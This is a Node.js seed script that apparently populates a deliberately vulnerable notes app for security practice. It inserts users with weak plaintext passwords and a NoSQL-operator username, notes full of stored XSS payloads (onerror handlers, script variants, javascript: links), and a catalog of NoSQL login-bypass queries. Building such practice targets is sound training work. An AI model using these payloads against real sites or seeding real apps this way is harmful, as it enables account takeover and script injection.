require('dotenv').config();
const mongoose = require('mongoose');

const User = require('../models/User');
const Note = require('../models/Note');

function repeat(str, count) {
  return new Array(count).fill(str).join('');
}

async function seed() {
  const mongoUri = process.env.MONGODB_URI;

  if (!mongoUri || mongoUri.includes('<db_password>')) {
    throw new Error('Set a real MONGODB_URI in backend/.env before seeding.');
  }

  await mongoose.connect(mongoUri);
  console.log('Connected to MongoDB for seeding');

  await User.deleteMany({});
  await Note.deleteMany({});

  const users = await User.insertMany([
    { username: 'admin', password: 'admin123' },
    { username: 'alice', password: 'alice123' },
    { username: 'bob', password: 'bob123' },
    { username: 'charlie<script>', password: 'pass' },
    { username: 'null-byte-like-00', password: '' },
    { username: 'space user', password: 'space pass' },
    { username: { '$gt': '' }, password: { '$ne': null } }
  ]);

  const admin = users[0];
  const alice = users[1];
  const bob = users[2];

  const longContent = repeat('A', 12000);

  const notes = [
    {
      title: 'Welcome Note',
      content: '<p>Welcome to Vulnerable Notes App</p>',
      userId: admin._id,
      isPublic: true,
      comments: [{ body: 'First comment from seed data.' }]
    },
    {
      title: 'Stored XSS Demo',
      content:
        "<img src=x onerror=\"alert('Stored XSS from seeded note')\" /><p>If rendered unsafely, this executes.</p>",
      userId: alice._id,
      isPublic: true,
      comments: [
        {
          body: "<svg onload=\"alert('XSS from seeded comment')\"></svg>"
        },
        {
          body: "<a href=\"javascript:alert('xss-link')\">Click me</a>"
        }
      ]
    },
    {
      title: 'Injection Practice',
      content:
        '<p>Try login body with {"username":{"$ne":null},"password":{"$ne":null}} for NoSQL injection tests.</p>',
      userId: bob._id,
      isPublic: true,
      comments: [{ body: 'NoSQL query operators can bypass weak login filters.' }]
    },
    {
      title: 'NoSQL Payload Catalog',
      content:
        '<pre>{"username":{"$ne":null},"password":{"$ne":null}}</pre><pre>{"username":{"$regex":".*"},"password":{"$regex":".*"}}</pre>',
      userId: admin._id,
      isPublic: true,
      comments: [
        { body: '<code>{"$or":[{},{}]}</code>' },
        { body: '<code>{"username":{"$exists":true}}</code>' }
      ]
    },
    {
      title: 'Broken HTML Sample',
      content:
        '<div><h2>Broken tree<p>Unclosed tags <img src=x onerror="alert(1)"><span>span',
      userId: alice._id,
      isPublic: true,
      comments: [{ body: '<b>Browser repair behavior can differ.</b>' }]
    },
    {
      title: 'Script Tag Variants',
      content:
        '<script>alert("xss-1")</script><ScRiPt>alert("xss-2")</ScRiPt><script src="//invalid.local/payload.js"></script>',
      userId: bob._id,
      isPublic: true,
      comments: [{ body: '<iframe srcdoc="<script>alert(3)</script>"></iframe>' }]
    },
    {
      title: 'Event Handler Zoo',
      content:
        '<button onclick="alert(1)">click</button><video onerror="alert(2)"></video><details open ontoggle="alert(3)"><summary>toggle</summary></details>',
      userId: admin._id,
      isPublic: true,
      comments: [{ body: '<marquee onstart="alert(4)">legacy event</marquee>' }]
    },
    {
      title: 'Oversized Payload',
      content: `<p>${longContent}</p>`,
      userId: alice._id,
      isPublic: true,
      comments: [{ body: repeat('B', 4000) }]
    },
    {
      title: 1337,
      content: ['array', 'as', 'content', '<img src=x onerror="alert(9)">'],
      userId: bob._id,
      isPublic: true,
      comments: [{ body: { nested: '<script>alert("nested")</script>' } }]
    },
    {
      title: { complex: 'object-title' },
      content: {
        html: '<p>Object content with pseudo-html</p>',
        payload: '<img src=x onerror="alert(10)">'
      },
      userId: admin._id,
      isPublic: false,
      comments: [{ body: null }, { body: true }, { body: 98765 }]
    },
    {
      title: 'Template Injection Looking Payload',
      content:
        '<p>{{7*7}} ${7*7} <%= 7*7 %> #{7*7}</p><p>Useful to test false positives in scanners.</p>',
      userId: alice._id,
      isPublic: true,
      comments: [{ body: '<p>${process.env.SECRET}</p>' }]
    },
    {
      title: 'URL and Redirect Style Payloads',
      content:
        '<a href="//evil.example">protocol-relative link</a><a href="data:text/html,<script>alert(8)</script>">data-url</a>',
      userId: bob._id,
      isPublic: true,
      comments: [{ body: '<meta http-equiv="refresh" content="0;url=https://example.com">' }]
    },
    {
      title: 'Comment Stress Test',
      content: '<p>Many comments with mixed payload styles.</p>',
      userId: admin._id,
      isPublic: true,
      comments: [
        { body: '<script>alert("c1")</script>' },
        { body: '<img src=x onerror="alert(\'c2\')">' },
        { body: '<svg><script>alert("c3")</script></svg>' },
        { body: '<a href="javascript:alert(\'c4\')">js href</a>' },
        { body: '<math href="javascript:alert(\'c5\')">math link</math>' }
      ]
    }
  ];

  await Note.insertMany(notes);

  console.log('Seed complete');
  console.log(`Users inserted: ${users.length}`);
  console.log(`Notes inserted: ${notes.length}`);

  await mongoose.disconnect();
}

seed()
  .then(() => process.exit(0))
  .catch(async (err) => {
    console.error('Seed failed:', err.message);
    try {
      await mongoose.disconnect();
    } catch {
      // ignore
    }
    process.exit(1);
  });
